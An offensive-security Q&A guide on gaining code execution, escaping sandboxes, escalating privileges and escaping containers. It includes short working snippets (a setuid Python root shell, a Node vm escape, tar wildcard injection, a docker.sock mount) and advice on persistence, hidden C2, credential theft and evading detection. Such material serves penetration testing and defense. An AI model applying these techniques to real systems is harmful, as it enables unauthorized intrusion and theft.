# Privilege Escalation Foothold · Choosing Execution Primitives When Command Execution Is Restricted

### I've got an injection point, but haven't confirmed whether it's "command execution"
**Q1**: I have a controllable injection point (SQLi/SSTI/deserialization/expression) — can I actually get command execution? How do I first determine the "capability level" of the primitive?
**A1**: Grade the primitive first; don't rush to `whoami`. From weak to strong: file read < file write < restricted evaluation < arbitrary code execution (same-process language layer) < arbitrary command execution (can spawn a child process). The criterion is to probe level by level: can read `/etc/passwd` (read) → can land a controllable file (write) → can trigger out-of-band DNS/HTTP (evaluation + network) → can get `id` echoed back (command). Don't assume the highest level; plan from the level you can currently confirm.
**Q2**: I've confirmed "can evaluate but spawning a child process is blocked" — what does that tell me?
**A2**: You're stuck at the wall between the language layer and the system layer — usually `disable_functions`, a runtime sandbox, seccomp, or spawn being hooked. The right mindset is not to chase `system()`, but to use "same-process language primitives" to accomplish subsequent actions, downgrading the obsession with "command execution" into "what effect do I actually want to achieve".
**Q3**: So how do I break down the effect I want to achieve?
**A3**: Break it into three hard requirements: reading credentials (files/memory/environment variables), lateral connectivity (initiating outbound connections/port probing), and persistence (landing a webshell/scheduled task). Each has a language-layer implementation path that doesn't depend on spawn. If all you need tonight is "read credentials", spawn being blocked doesn't matter at all.
**Q4**: What if I haven't even confirmed "can evaluate", and only have a blind injection point?
**A4**: Go out-of-band (OOB) to confirm: craft a payload that makes the target initiate a DNS/HTTP request, and use a controllable receiver to confirm evaluation occurred. Out-of-band is the most reliable "primitive existence" evidence in a blind state, more stable than time-based blind injection.
**Q5**: Out-of-band doesn't work either (all outbound blocked) — where do I turn when this path is walled off?
**A5**: Turn to the "inbound dimension": if you can't get out, find a channel in the response — time-based blind (sleep differences), boolean-based blind (page differences), error echo (stuff results into error messages). Outbound being sealed off doesn't mean the primitive doesn't exist; it only changes the channel through which you observe the primitive, orthogonally shifting "confirm execution" from the network channel to the time/content channel.
**Q6**: The primitive is confirmed to exist but is extremely weak (only boolean blind) — is it worth continuing?
**A6**: Yes, but switch tactics: weak primitives suit "precise value extraction", not "interaction". Use it to dump a high-value file byte by byte (config/private key/token), then after getting credentials, bring in a strong channel (SSH/DB direct connection/cloud API). The correct use of a weak primitive is "one-shot key theft", not "using it as a shell".

### In PHP, disable_functions has banned system/exec entirely
**Q1**: I have PHP code execution, but disable_functions has banned a whole bunch of command functions — what cards are left?
**A1**: Enumerate first rather than guess. Use `get_defined_functions` against the disabled list to find escaped execution families: `proc_open`/`popen`/`pcntl_exec`/`passthru`/`shell_exec`/`system` are often misconfigured with one or two left out. Probe each with `function_exists`; if any is alive, use it directly.
**Q2**: The command family really is all banned — are there other execution dimensions?
**A2**: Turn to the "bypass spawn" dimension: `LD_PRELOAD` + `mail()`/`error_log()` to trigger a child process loading a malicious .so; `putenv` + `GCONV_PATH` via iconv; FFI (PHP 7.4+ and enabled) to call libc directly; `imap_open` historical injection. These aren't on the list because they're not essentially "command functions".
**Q3**: What prerequisites does the LD_PRELOAD route need, and how do I judge feasibility?
**A3**: Three prerequisites: can write files (land the .so), a function that forks a child process isn't banned, and `putenv` isn't banned. Criterion: confirm you can write to an executable directory, `function_exists('putenv')`, and find a trigger point. If any is missing, switch to GCONV_PATH (doesn't depend on fork, depends on iconv triggering).
**Q4**: I'm not sure whether FFI is on — how do I quickly judge?
**A4**: `class_exists('FFI')` and `ini_get('ffi.enable')` is not disabled. If on, it's nuke-level — `FFI::cdef` declares `system` and calls it, bypassing all PHP-layer restrictions. This is a dimension disable_functions can't defend against at all.
**Q5**: All native bypasses fail (no write permission, FFI off, putenv banned) — do I give up?
**A5**: Don't give up; orthogonally turn to the "pure PHP effect" dimension: read files with `file_get_contents`/stream wrappers; connect to the intranet with `fsockopen`/`stream_socket_client` writing your own protocol; hit intranet services with SSRF-style requests. Give up "getting a shell" and use PHP directly as an attack client.
**Q6**: The environment is PHP-FPM — can I just bypass the PHP layer entirely?
**A6**: Consider attacking FPM itself: if you can reach port 9000 or the unix socket, use the FastCGI protocol to directly deliver `PHP_VALUE` to override `auto_prepend_file`/disable disable_functions. Orthogonally shift "application-layer restriction" to "protocol-layer reconfiguration", bypassing the current worker's ini constraints.

### On Windows, cmd.exe / powershell.exe are explicitly restricted
**Q1**: I have a point that can start processes, but cmd.exe and powershell.exe are blocked by AppLocker/Software Restriction Policies. How do I first confirm the constraint boundary?
**A1**: First probe the policy type: run cmd to see whether it's "not found" or "blocked by policy" (different wording). AppLocker by default allows Microsoft-signed binaries under `%WINDIR%`, while user-writable directories are blocked. First confirm "which paths/which signatures are allowed", then choose the primitive.
**Q2**: cmd is blocked — how else can I execute command logic?
**A2**: Turn to the LOLBins dimension: system-native, Microsoft-signed, usually whitelisted — `mshta`, `regsvr32`, `rundll32`, `wmic`, `msbuild`, `installutil`, `cscript/wscript`. They can indirectly execute code or scripts, bypassing the explicit block on cmd/powershell.
**Q3**: The PowerShell binary is blocked, but I still want .NET capability?
**A3**: PowerShell ≠ powershell.exe. Switch hosts to load the same CLR: `msbuild` inline tasks, `installutil` uninstall hooks, or a self-written C# runspace host. The language runtime is still there, just through an entry point that isn't explicitly restricted.
**Q4**: LOLBins are also blocked by script rules (even .hta/.js won't run) — where do I turn when this path is walled off?
**A4**: Orthogonally turn to the "trusted directory/DLL loading" dimension: find writable subpaths in AppLocker-whitelisted directories (classically `Tasks`, some `Temp` exceptions), or use DLL side-loading — drop a malicious DLL into a trusted program's search path and let it load. Execution rights orthogonally shift from "starting a process" to "loading a module in-process".
**Q5**: I don't need a new process at all, just want to read something — is there a lighter primitive?
**A5**: Yes. In many scenarios what you want is files/registry/credentials, and the capability of an already-running, trusted process (e.g. via WMI queries, registry reads, SMB access to ADMIN$) is enough, without touching the blocked interpreter at all. First ask "do I actually want execution or data" — if data, don't fight the execution policy.

### PowerShell is in Constrained Language Mode (CLM)
**Q1**: I got into PowerShell but `$ExecutionContext.SessionState.LanguageMode` shows ConstrainedLanguage, and many things can't be called. What does this restrict?
**A1**: CLM bans .NET type invocation, Add-Type, reflection, and other abilities to "escape to arbitrary code", allowing only core cmdlets. Criterion: first confirm whether it's CLM or AppLocker-linked (CLM is often triggered by WDAC/AppLocker). This determines whether the bypass is "downgrading the language mode" or "switching hosts".
**Q2**: Is there a way to directly downgrade the language mode back to FullLanguage?
**A2**: There are several classic ideas: if CLM is triggered by the `__PSLockdownPolicy` environment variable and I can set environment variables and start a new powershell, it can be bypassed; or use a host not constrained by CLM (self-written runspace, old engine v2 if present). First confirm the trigger source and treat the symptom.
**Q3**: Can't change the environment variable, and the v2 engine is gone too?
**A3**: Turn to the "cmdlet assembly" dimension: core cmdlets are still usable under CLM — `Get-Content`/`Set-Content` to read/write files, `Invoke-WebRequest` to go out, `Get-WmiObject` to query. Many goals (reading credentials, downloading, intranet requests) don't need .NET reflection and can be done with pure cmdlets.
**Q4**: I really need to execute shellcode or call APIs, and pure cmdlets aren't enough — where do I turn when this path is walled off?
**A4**: Orthogonally turn to the "leave PowerShell entirely" dimension: since PS is locked down by CLM + policy, switch to a CLR host (msbuild/installutil), switch script engines (JScript/VBScript if not locked), or just write a compiled .NET executable and land it for execution. Don't hang yourself on the PS tree alone; the carrier of execution primitives should be diverse to begin with.
**Q5**: Switching hosts is also fully blocked by WDAC (application control is very strict)?
**A5**: That means it's a strong WDAC environment, and hard bypassing is costly. Strategic shift: don't chase local arbitrary code, turn to "lateral movement with credentials" — collect credentials/tickets in place, and go execute on a machine with looser policy. When execution is restricted, the optimal solution is often to switch machines rather than gnaw at the current one's policy.

### Deserialization gadget can trigger but has no echo
**Q1**: I've confirmed the deserialization point is controllable and there's a usable gadget chain, but hitting it produces no page change and I don't know if it worked. What first?
**A1**: Don't rush to an RCE chain; first use a "probe chain/out-of-band chain" to confirm execution occurred. Use a minimal gadget that only triggers a DNS/HTTP outbound connection (or makes it sleep) to confirm the chain really ran. The criterion is receiving an out-of-band request or the response slowing down — first prove "the chain works", then talk about "getting results".
**Q2**: Out-of-band confirms the chain works, but I want command results — how do I turn no-echo into echo?
**A2**: Three routes: out-of-band exfiltration (stuff command output into a DNS subdomain/HTTP parameter and send it out), write a file to a web-accessible path and then read it, or use a gadget variant that returns values to backfill results into the response. Which to choose depends on whether the target can go out and whether there's a web-readable directory.
**Q3**: The target can't go out, and there's no obvious web-readable/writable directory?
**A3**: Turn to the "land a webshell/in-memory shell in place" dimension: deserialization in many languages can directly inject an in-memory shell (without landing a file), subsequently triggered via a specific header/parameter and echoing back. Upgrade "one-shot no-echo RCE" to "a resident channel with echo", and the problem shifts from extracting results to normal interaction.
**Q4**: The gadget chain doesn't work under this version/dependency (ClassNotFound etc.) — where do I turn when walled off?
**A4**: Orthogonally turn to the "switch gadget source" dimension: the chain depends on what's in the target's classpath. First enumerate dependencies (error messages, jar fingerprints, version probing), and switch to a chain matching existing dependencies; or don't chase RCE, and use a chain requiring only JDK-native classes for weaker but more universal effects like JNDI/file read/SSRF. Chain selection is essentially "matching the target's dependency manifest".
**Q5**: Can't even find a usable chain (dependencies too clean)?
**A5**: Downgrade the goal: even if deserialization can't RCE, it often can still do DoS, SSRF, file read/write probing, or trigger JNDI injection for secondary exploitation. Let go of the expectation that "this point must RCE", and let it serve as a springboard for "intranet probing/secondary injection" — its value remains.

### SSTI lands in a restricted sandbox template engine
**Q1**: I've confirmed it's SSTI (e.g. Jinja2/Freemarker-like), but the engine has a sandbox on and conventional payloads throw SecurityError. What do I judge first?
**A1**: First judge "what layer the sandbox blocks": whether it blocks attribute access (`__class__`/`__globals__`), blocks specific builtins, or blocks the call itself. The criterion is probing step by step which one errors — can you access objects, can you get attributes, can you call. Locate that specific wall, and only then is there a direction for bypass.
**Q2**: The classic path of attribute traversal (climbing the MRO to find exploitable classes) is locked down by the sandbox?
**A2**: Turn to the "bypass attribute filtering" dimension: use the attr filter/getattr equivalent, use `|attr('__cl'+'ass__')` concatenation to bypass keyword blacklists, use objects already exposed in the request context (config, request, self) as a springboard. Sandboxes often only blacklist a few strings, and string-layer obfuscation often gets through.
**Q3**: The sandbox has been upgraded, blocking even concatenation and filters — where do I turn when walled off?
**A3**: Orthogonally turn to the "don't chase RCE, just want information" dimension: even sandboxed, SSTI usually can still read sensitive objects in the template context (config, keys, session keys, DB connection strings). Getting the secret key may let you forge signatures/sessions, an effect no less than RCE. Shift the goal from "executing commands" to "leaking context secrets".
**Q4**: There are no valuable objects in the context either?
**A4**: Turn to the "engine features" dimension: different engines have their own escape surfaces (Freemarker's `new`/`Execute`, Velocity's class loading, Twig's filter registration). First fingerprint precisely to the engine and version, and hit that engine's known sandbox escape surface, rather than applying generic payloads. If the fingerprint is wrong, all payloads are wasted.
**Q5**: The engine sandbox truly has no known escape (patch is very new)?
**A5**: Downgrade to "expression-layer leverage": being able to compute numbers, concatenate strings, and trigger the engine to request external resources is often enough to do SSRF, blind injection amplification, or read/render other sensitive templates. Accept that this point can't get RCE, and incorporate it into the overall chain as a "restricted but usable evaluation primitive", rather than stubbornly grinding on the escape.
### Java application has SecurityManager or class loading restrictions
**Q1**: I've confirmed Java code execution, but the moment I call `Runtime.exec` it throws AccessControlException, which means SecurityManager is watching. How do I locate it first?
**A1**: First read its policy boundary: which permissions are granted, which are denied. The criterion is probing operation by operation—`System.getProperty`/`FilePermission` to read a probe directory, `SocketPermission` to test connectivity. A permission table tells me which primitives are still alive; don't guess.
**Q2**: exec is banned but reflection works—can I bypass it?
**A2**: The classic approach is to disable SM via reflection: `System.setSecurityManager(null)`—if the `setSecurityManager` permission isn't denied, just rip it off. Or reflectively modify the `Policy` singleton. The criterion is whether these two actions throw exceptions; as long as one survives, it's one step to done.
**Q3**: Reflection is also blocked dead by policy?
**A3**: Switch to the "bypass the JVM layer" dimension: JNI/custom ClassLoader to load a trusted jar, a reflective variant via `ProcessBuilder`, or find an already-authorized privileged block in business code as a springboard (code inside an `AccessController.doPrivileged` block isn't constrained by the caller's permissions). Finding a privileged hole is cheaper than attacking policy head-on.
**Q4**: Not a single privileged crack found—where do I turn when walled off?
**A4**: Orthogonally switch to the "achieve without exec" dimension: in Java, reading files, connecting to the intranet, running SQL, and sending HTTP all don't need exec. If the goal is lateral movement or reading credentials, just use JDBC/HttpClient/NIO directly. SM mainly blocks command execution and sensitive IO; business-layer networking is usually open.
**Q5**: I really need to run a binary locally (like mimikatz)?
**A5**: Change the battlefield: the obsession with running a binary locally is often wrong. Convert credential-type needs into "grab with Java's internal APIs"—plaintext passwords in JDBC connection strings, session caches, Spring environment variables. If you truly need to run a local tool, you shouldn't do it in a process constrained by SM; pivot laterally to a looser machine.

### Node.js got eval but is locked in a vm sandbox or permission model
**Q1**: I got `eval`/`Function` evaluation in a Node app, but the code runs inside `vm.runInContext` and can't reach `process`/`require`. What do I judge first?
**A1**: Judge the "sandbox model": the vm module's sandbox doesn't isolate the prototype chain; the classic escape is climbing back to the main context via `this.constructor.constructor('return process')()`. First probe what `this` is and whether the constructor chain can be walked. The criterion is whether you can get `process`.
**Q2**: Does getting `process` equal RCE?
**A2**: Basically yes—`process.mainModule.require('child_process').exec` is one step to spawn. But note Node 20+'s `--experimental-permission`: even with process, spawn/fs may be blocked by the permission model. The criterion is to first run a harmless `child_process.exec('id')` and see whether it throws ERR_ACCESS_DENIED.
**Q3**: permission model blocks child_process and fs—where do I turn when walled off?
**A3**: Orthogonally switch to the "pure JS effect" dimension: Node's built-in http/https/net/dns are usually still open, so you can write your own protocol to connect to the intranet, send requests, and exfiltrate via DNS. The evaluation primitive is still there, just spawn and fs are cut; use Node as an attack client rather than a shell host.
**Q4**: I need to land a webshell for persistence, but fs is restricted?
**A4**: Switch to the process.env and memory dimension: hang the payload onto an already-loaded module's export object (monkey-patch a middleware), and change the trigger path to be controlled by request parameters. Equivalent to an in-memory shell—bypass fs permissions without writing to disk. The prerequisite is being able to climb to the require cache.
**Q5**: Can't even get `this.constructor.constructor` (vm2/isolated-vm and the like)?
**A5**: Lower expectations: isolated-vm is true isolation, don't fight it head-on. Use the evaluation point as an "information extractor"—if it can compute, concatenate, and return results, that's enough to dump the context objects injected into the sandbox (user, config, db handle passed in by the business). Orthogonally switch from "escape the sandbox" to "loot the objects exposed inside the sandbox".

### Python eval but builtins are emptied
**Q1**: I can inject an expression in Python, but `__builtins__` is replaced with an empty dict, and `open`/`exec`/`__import__` are all gone. What first?
**A1**: First confirm whether it's really empty or just hidden. In Python, builtins can often be climbed back via objects: any object's `.__class__.__mro__[-1].__subclasses__()` traverses to something like `warnings.catch_warnings`, and from its `__globals__` you get builtins back. The criterion is whether you can get a non-None object.
**Q2**: Expression mode can't use statements—what do I do?
**A2**: eval only eats expressions, not `import`/`for`. But list comprehensions, generators, and assignment expressions (walrus) are all expressions; the call form of `__import__` is taken from the climbed-back builtins. Logically expressions and statements are equivalent, just with tightened syntax.
**Q3**: The object-climbing path is blocked by an AST checker (blacklisting `__` keywords)?
**A3**: Switch to the "string construction" dimension: `__class__` can be assembled from `"_"*2+"class"+"_"*2`, `getattr` can be bypassed with hex/oct expressions, or use `vars()`/`globals()` (if not banned) to skip dunders directly. Filtering string constants at the AST layer is hard; it's usually a token-layer blacklist, so string concatenation bypasses it.
**Q4**: AST whitelist mode (only arithmetic allowed), can't assemble anything—where do I turn when walled off?
**A4**: Orthogonally switch to the "read context variables" dimension: AST whitelists often allow identifier references. Variables passed in by the business (request, user, db) are themselves complete objects; referencing them directly needs no dunders. Turn "escape the sandbox" into "exploit the objects already injected into the sandbox".
**Q5**: The context is clean too?
**A5**: Admit this is a severely restricted evaluation primitive; use it as "computational leverage": assist blind injection positioning, amplify string searches, compute crypto offsets. Don't expect every eval to yield RCE; weak primitives often exist as one link in the middle of a chain, not the endpoint.

### Reverse shell just won't pop
**Q1**: I have reliable RCE, but bash/nc/curl callbacks all time out—what does that mean?
**A1**: Outbound is restricted (firewall egress policy) or the domain/protocol is censored. First probe the cause in layers: does ICMP go through? Do common TCP ports (80/443/53) go through? Does UDP 53 go through? This determines which channel to use.
**Q2**: TCP 80/443 go through but nc reverse still fails?
**A2**: Possibly a forced HTTP proxy/deep packet inspection. Switch to a channel that "looks like HTTP": build your own callback payload with curl long-polling, or go over websocket. Protocol masquerading gets past most L7 egress inspection.
**Q3**: Only DNS outbound?
**A3**: Switch to the DNS channel: build a DNS tunnel using iodine/dnscat2-style ideas. The downside is it's slow, but it's enough for an interactive shell. The prerequisite is controlling an authoritative NS for a domain. DNS is one of the least-censored channels.
**Q4**: Reverse connection is completely dead, only outbound pull-type (can actively request)—where do I turn when walled off?
**A4**: Orthogonally switch to the "webshell/forward polling" dimension: stop popping, instead have the target machine run a minimal "poll for instructions" client that pulls from our HTTP every N seconds. Or just stay in webshell interactive mode and stop chasing an interactive shell. Reverse is just a form; delivering instructions is the goal.
**Q5**: Even outbound pull is blocked (complete island)?
**A5**: Switch to the "inbound channel" dimension: if the target has an external service (the one I access from outside), use it as C2—hide the webshell in a business interface, and deliver instructions via HTTP request parameters. The correct C2 for an island machine is "through the service it exposes externally" rather than it actively going out.

### Got a shell but it's not an interactive tty
**Q1**: A dumb shell came back; I can type commands but there's no history, no tab, and `sudo`/`ssh`/`vi` all blow up. Should I upgrade to a tty?
**A1**: Judge whether it's necessary. For one-off file retrieval/scheduling a cron job, no tty needed; forcing an upgrade exposes you instead. Upgrade only for interactive sudo privilege escalation, running tmux, or editing configs. The criterion is "does the next action depend on terminal semantics".
**Q2**: Decided to upgrade—what are the standard three tricks on Linux?
**A2**: `python -c 'import pty; pty.spawn("/bin/bash")'`, `script -qc /bin/bash /dev/null`, or `stty raw -echo; fg` (on the local nc side) in combination. Pick one of three based on target availability; machines with a scripting language prefer the pty method.
**Q3**: Target has neither python nor script—what do I do?
**A3**: Switch to socat: `socat file:$(tty),raw,echo=0 tcp-listen:...` + target side `socat exec:'bash -li',pty,stderr...`. The socat binary is present in many images; if truly absent, wget/curl a statically compiled version up first (if you can write files).
**Q4**: Upgraded the tty but `stty` dimensions are messed up and Ctrl-C drops the connection—where do I turn when walled off?
**A4**: Orthogonally switch to the "don't chase a local tty" dimension: start SSH. Use the current shell to generate a key, append it to the target's `authorized_keys` (if writable), and the channel from our SSH callback is a native tty. Do all future interaction over SSH, treating the reverse shell only as a "bootstrap springboard".
**Q5**: SSH port isn't open and can't be opened?
**A5**: Switch to tmux/screen landing: start a background tmux session, enter it via `tmux attach` from the reverse shell, and you naturally get full terminal semantics. Or use a web-side shell (wetty/gotty) to start a local HTTP terminal on the target and access it through a tunnel.

### On Linux, after enumerating SUID binaries, how to pick
**Q1**: Running `find / -perm -4000` lists a pile of SUID binaries—which do I start with?
**A1**: Rank in three tiers: first, the classics covered by GTFOBins (`find`/`vim`/`less`/`python`/old `nmap`), just look up the table and apply; second, non-standard/in-house SUID (vendor private stuff), reverse it or string-search for command concatenation; third, old-version system components (`pkexec`/`sudo`/`chfn` and other CVE regulars), check the CVE table.
**Q2**: Nothing matches in GTFOBins, it's in-house SUID—how do I start?
**A2**: First strings + ltrace to see whether it calls external commands. If it concatenates strings and runs `system("cp ...")`, PATH hijacking or argument injection works; if it calls with absolute paths, see whether you can influence it via environment variables (`LD_PRELOAD` if not cleared, `IFS` separator) or argument-parsing bugs.
**Q3**: The binary clears PATH and environment, and uses absolute paths too?
**A3**: Switch to the "read-file/write-file SUID" dimension: not every SUID needs to yield a shell. A SUID that can read arbitrary files as root (a custom log reader, say) is enough to dump `/etc/shadow`/private keys; a SUID that can write arbitrary files can modify `/etc/passwd`/write sudoers. Lower the goal, from "privilege escalation" to "value extraction".
**Q4**: Tried everything, no breakthrough—where do I turn when walled off?
**A4**: Orthogonally switch to the "non-SUID escalation surface" dimension: capabilities (`getcap -r /`), sudo -l, writable cron scripts, root services writing to PATH, kernel exp, group permissions (docker/lxd/disk groups go straight to root). SUID is just a small slice of the escalation surface; when stuck, enumerate the whole matrix.
**Q5**: Ran the whole matrix and still no solution?
**A5**: Admit the local escalation path isn't obvious, switch to lateral movement: grab credentials the current user can reach (`.bash_history`, private keys, passwords in configs, browser storage) and try them on another machine; or stay at low privilege and still complete the task (read business data, act as a pivot)—don't treat "must be root" as a hard requirement.
### `sudo -l` has entries but NOPASSWD is tightly restricted
**Q1**: `sudo -l` shows I can run a few specific commands as root, but the arguments are restricted. What do I look at first?
**A1**: Two things: whether the command has a sudo escape entry on GTFOBins (`awk`/`less`/`man`/`vi` embed a shell directly); whether the arguments contain wildcards (things like `sudo /path/prog *`, where you can splice in arguments). The former is a one-step win, the latter is the most classic misconfiguration.
**Q2**: It's a wildcard misconfiguration (e.g. `sudo tar *`) — how do I exploit it?
**A2**: Use tar's `--checkpoint-action=exec=`-style feature, or rsync's `-e`, or find's `-exec`. The principle is to make the program interpret some argument as an "execute action". Create a file named like an argument (`--checkpoint-action=...`) in the current directory, and it gets injected when the wildcard expands.
**Q3**: The arguments are completely fixed, and I can only run one specific command with specific arguments?
**A3**: Shift to the "side effects of the command itself" dimension: even with fixed arguments, if the command is an editor/pager/compression tool, they often have a shell escape built in. Or if the command is a custom script, read the script contents to find a secondary injection point (what it calls, how arguments are passed).
**Q4**: The command is a custom script running as root, and the script reads a config I don't control — where do I pivot when blocked?
**A4**: Orthogonally shift to the "file timing" dimension: check whether the config/log/temp files the script reads are writable by me, or whether there's a short window before it reads them. TOCTOU, symlink replacement, and race conditions are the classic breakpoints in this scenario. When the sudo command is fixed, the attack surface shifts to the filesystem state it depends on.
**Q5**: The dependency files are all root-owned too, no race?
**A5**: Downgrade the usage: even if you can't escalate privileges, the NOPASSWD command itself is an information primitive — if you can read some file as root (e.g. `sudo cat /var/log/xxx`), credentials found in the logs are enough for lateral movement. Treat the sudo entry as a "root-view information reader" rather than a privilege-escalation springboard.

### How to use Linux capabilities after enumerating grants
**Q1**: `getcap -r /` found a few non-standard SUID but capability-bearing binaries. What do I look at first?
**A1**: Classify by capability: `cap_setuid` allows setting uid (nearly equivalent to SUID); `cap_dac_read_search`/`cap_dac_override` directly read any/write any file; `cap_sys_admin` is omnipotent; `cap_net_raw` can sniff/spoof; `cap_sys_ptrace` can attach to any process. Each has a different exploitation path.
**Q2**: It's `cap_setuid+ep` on python/perl/ruby?
**A2**: One-step root: `python -c 'import os;os.setuid(0);os.system("/bin/bash")'`. A capability on an interpreter is equivalent to turning the interpreter into SUID, even more flexible than classic SUID.
**Q3**: It's `cap_dac_read_search` on `tar`/`cp`, read-only?
**A3**: Use it to dump `/etc/shadow`, other users' private keys, `/root/.ssh/*`. Once you have the hash or key, take another path (offline cracking/SSH). A read primitive can't escalate directly, but it can be cashed into "credentials for another identity" — equivalent effect.
**Q4**: It's `cap_sys_ptrace` — how do I use this?
**A4**: Attach to a root process and inject code. Find a long-running root process (e.g. a systemd service), use gdb/a self-written ptrace client to call `execve`, or inject shellcode. The criterion is whether you can attach (PTRACE_ATTACH return value).
**Q5**: They're all weak capabilities (`cap_net_bind_service` and the like), no privilege escalation — where do I pivot when blocked?
**A5**: Orthogonally shift to the "capabilities can assist lateral movement/persistence" dimension: `cap_net_raw` can sniff plaintext intranet traffic to grab credentials; `cap_net_bind_service` can bind low ports to run a fake service and phish credentials. Use weak capabilities as reconnaissance/phishing primitives, don't force privilege escalation.

### When to dare run a kernel exp
**Q1**: All userland privilege-escalation paths tried with no breakthrough, and the kernel version looks like it has a known exp. Should I run it?
**A1**: Three thresholds: first, whether the environment can tolerate a crash (production/shared/strict HIDS — don't run it); second, whether the exp is compiled for the exact version of that distro (kernel exps are version-sensitive); third, whether there's a rollback plan (what to do if it crashes). Only act when all three are satisfied, otherwise build up other paths first.
**Q2**: The environment allows it — how do I choose the exp?
**A2**: Prefer "data-structure class" and "logic-bug class" (Dirty Pipe, Dirty Cow, OverlayFS privilege escalation, nf_tables class) — high success rate, narrow impact; avoid SLUB/UAF universal exps (crash-prone, need precise offsets). The criterion is the stability description and supported kernel versions in the exp README.
**Q3**: The build environment doesn't match (target has no gcc) — what do I do?
**A3**: On the attack machine, use musl-cross/static compilation for the corresponding architecture version, then land and run it. Or find a precompiled blob (use it only if the version matches). Never install gcc on the target — too noisy.
**Q4**: Ran it once, no privilege escalation and no crash — how do I judge the state?
**A4**: Don't run it repeatedly. Check dmesg/syslog for traces (EDR/audit often watch kernel errors), see whether the exp has side effects of "target state changed after one exploitation" (e.g. a file created/some process injected). Determine whether it's "didn't trigger" or "triggered but didn't succeed" — the two need different responses.
**Q5**: The exp caused a kernel panic on the target — where do I pivot when blocked?
**A5**: Orthogonally shift to "this path can't be taken again", and immediately assess whether you're already exposed. The probability of being noticed after reboot is high; pivot to "using currently obtained credentials for fast lateral movement", don't try again on the same box. A kernel exp is an action that "either succeeds or burns the trail" — failure is the cost.

### Want to escape from a container to the host
**Q1**: I got root inside a container/Docker and want to jump to the host. What do I judge first?
**A1**: Three signals for a quick judgment: does `/.dockerenv`/`/run/.containerenv` exist? Does `/proc/1/cgroup` contain docker/kubepods strings? Does `ls /` look like a minimal image? After confirming it's a container, ask "is it a privileged container" (`capsh --print` to see whether caps include sys_admin/sys_module).
**Q2**: It's a privileged container (--privileged or lots of caps)?
**A2**: One-step escape: `mount` the host root directory (things like `/dev/sda1`) into the container, or use the `cgroup release_agent` to trigger host execution, or load a kernel module. Privileged containers have a ton of escape primitives — pick any.
**Q3**: Not privileged, but docker.sock is mounted in?
**A3**: One-step equivalent root: use the docker client to connect to the sock and start a new container with `--privileged -v /:/host`. Mounting docker.sock into a container essentially grants host root to the container.
**Q4**: Not privileged, no sock, an ordinary container — where do I pivot when blocked?
**A4**: Orthogonally shift to the "kernel CVE + mount inspection" dimension: historical runc/containerd escape CVEs, writing `/proc/self/mem`, cgroup v1 release_agent if not remounted. Also check mount points — many environments mount host directories (e.g. logs/config) in, and writing key files (cron/authorized_keys) can also jump.
**Q5**: Kernel is patched too, no abnormal mounts — give up?
**A5**: Downgrade the tactics: no escape can still be valuable. Inside a container you can often reach other containers/host services through intranet services (K8s API, metadata service, intranet DB). Use the current pod as a springboard for lateral movement — better cost-effectiveness than stubbornly grinding on escape.

### Windows has SeImpersonate/SeAssignPrimaryToken privileges
**Q1**: `whoami /priv` shows I have SeImpersonatePrivilege (common on IIS/MSSQL/Exchange-type service accounts). What does this mean?
**A1**: It means you can use the "Potato family" for privilege escalation: as long as you can trick a SYSTEM process into giving you an impersonable token, you can become SYSTEM. The principle is the impersonation semantics during RPC/COM authentication. The criterion is whether the local machine has a triggerable RPC/COM surface (accounts with SeImpersonate are almost always in a service context, so usually yes).
**Q2**: Which Potato variant do I choose?
**A2**: Pick by OS version: old systems RottenPotato/JuicyPotato; newer systems where the COM port is blocked use PrintSpoofer (hitting the Spooler RPC) or RoguePotato; if it's new enough that even these are blocked, use GodPotato (via RPC)/DCOM variants. The criterion is first `sc query spooler` to check Spooler status, and whether you can start a COM server.
**Q3**: Have SeImpersonate but all Potatoes fail (Spooler off, COM port blocked)?
**A3**: Switch to using SeAssignPrimaryToken directly: if you still have this privilege, you can directly CreateProcessAsUser to start a process with someone else's token, provided you can get the token (enumerate existing processes with OpenProcessToken). One less step of "tricking SYSTEM into giving a token" — directly use another user's existing token.
**Q4**: Can't get a token either (can't OpenProcess to a high-privilege process) — where do I pivot when blocked?
**A4**: Orthogonally shift to the "lateral value of this service account" dimension: SeImpersonate is often on IIS/MSSQL-type service accounts, and these accounts may be machine accounts in the domain; machine accounts can read LDAP, may reach ADCS templates, may be hooked into databases. Without privilege escalation you can still do a lot laterally.
**Q5**: I just want SYSTEM on this box to do something?
**A5**: Downgrade the plan: many things "only SYSTEM can do" can actually be done with the current service account + service context (reading SAM needs SYSTEM, but reading lsass with a service account + SeDebug is enough; some registry keys are writable by service accounts). First pinpoint exactly which step needs SYSTEM — you may not need privilege escalation at all.

### Only file write, no direct execution
**Q1**: I've confirmed I can write files arbitrarily, but have no RCE primitive — how do I turn write into execution?
**A1**: Classify by "what the target process actively reads": under a web service, write a webshell (path must be accessible), write .htaccess/nginx config (if reload can be triggered), write SSH `authorized_keys` (if the target runs sshd), write crontab/systemd unit (if you have permission and the directory is scanned), write `.bashrc`/`.profile` (wait for next login), write interpreter pyc/`__pycache__` (loaded if newer than source). The choice depends on which paths you can write.
**Q2**: I can write but don't know where the web root is?
**A2**: Use "read-write probing": first write an identifiable marker file to several common paths (webroot candidates `/var/www/html`/`/usr/share/nginx/html`/custom), then access each from the web side to see which one echoes back. Or use a file-read primitive to first read the nginx/apache config to locate the root.
**Q3**: Web root not writable, SSH home directories also isolated — where do I pivot when blocked?
**A3**: Orthogonally shift to the "write triggers execution" dimension: find a location that root or a service periodically reads. Common ones like `/etc/cron.d/` (if writable), `/etc/logrotate.d/` (logrotate has postrotate scripts), `/etc/update-motd.d/` (root runs it on next SSH login), systemd's `/etc/systemd/system/`. Hand the execution timing to a system process.
**Q4**: All system directories read-only, can only write user space?
**A4**: Shift to the "phish the current user" dimension: modify the user's home directory `.bashrc`/`.zshrc`/`git hooks`/`.vimrc` — execute on the user's next operation. If the target is an account ops will use, this path is very reliable; the cost is just waiting.
**Q5**: The target user never logs in again (service account with no shell)?
**A5**: Accept that write can't produce direct execution, and use write as "supplementary credentials": write a malicious SSL certificate to phish MITM, write hosts to hijack resolution, write a public key somewhere for some future connection. The value of a write primitive isn't necessarily realized immediately — you can lie in wait.

### SQLi obtained but no xp_cmdshell / UDF / into outfile
**Q1**: I've confirmed SQL injection and it's a high-privilege account, but the common privilege-escalation paths (MSSQL `xp_cmdshell`, MySQL UDF, `SELECT INTO OUTFILE`, PostgreSQL `COPY PROGRAM`) all fail. How do I judge first?
**A1**: Judge the failure reason in layers: is it disabled (config off)? Is it no permission (even DBA can't enable it)? Or is it a secure-file-priv-type sandbox path restriction? Different reasons correspond to different workarounds. The criterion is in the error message — don't just look at "failed", look at the specific error code.
